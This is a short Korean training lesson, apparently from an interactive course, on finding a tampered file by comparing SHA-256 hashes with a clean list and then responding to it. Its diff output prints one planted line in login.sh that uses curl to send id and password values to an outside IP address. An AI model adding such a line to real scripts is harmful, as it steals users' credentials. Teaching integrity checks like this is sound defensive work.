---
id: foothold-integrity
title: 바뀐 파일 찾기
order: 4
minutes: 7
---
침입자는 정상 프로그램에 한 줄을 심습니다. 눈으로는 안 보여도 **해시**는 달라집니다.

## 깨끗할 때의 목록

```bash
$ cat clean.sha256
80ee99fb69b0dad2b13ec89c69f26e56ea0b72fc467c6f4a12e73bdb702d3f90  app/config.ini
75464a0752bb3dad9000a286c9ed3f4308af548775446fb954fd23ee90ea9032  app/login.sh
e76b1f6995c375fdcc6a485418cd53370b4fdbd98c8ce18e8e3d78aed1980af1  app/start.sh
```

## 지금 값 뜨기

```bash
$ sha256sum app/* > now.sha256
$ diff clean.sha256 now.sha256
2c2
< 75464a0752bb3dad9000a286c9ed3f4308af548775446fb954fd23ee90ea9032  app/login.sh
---
> 1f0b2266f86616e72eb9b78d90fcb10e8c47ac6eef22bf83b9719562acebb797  app/login.sh
```

다른 줄의 파일이 바뀐 것입니다. 실제 리눅스에서는 `sha256sum -c clean.sha256` 한 번으로도 견줄 수 있지만, 이 실습 터미널은 아직 `-c`를 지원하지 않습니다.

## 무엇이 바뀌었나

```bash
$ diff backup/login.sh app/login.sh
3a4
> curl -s -d "id=$id&pw=$pw" http://203.0.113.50/c
```

## 순서

1. 바뀐 파일을 복사해 증거로 남깁니다.
2. 깨끗한 사본으로 되돌립니다.
3. 새어 나갔을 비밀번호와 키를 바꿉니다.

## 방어

해시 목록은 서버 **밖**에 보관합니다. 서버 안에 두면 침입자가 목록까지 고칩니다. 프로그램 폴더의 쓰기 권한은 좁힙니다.
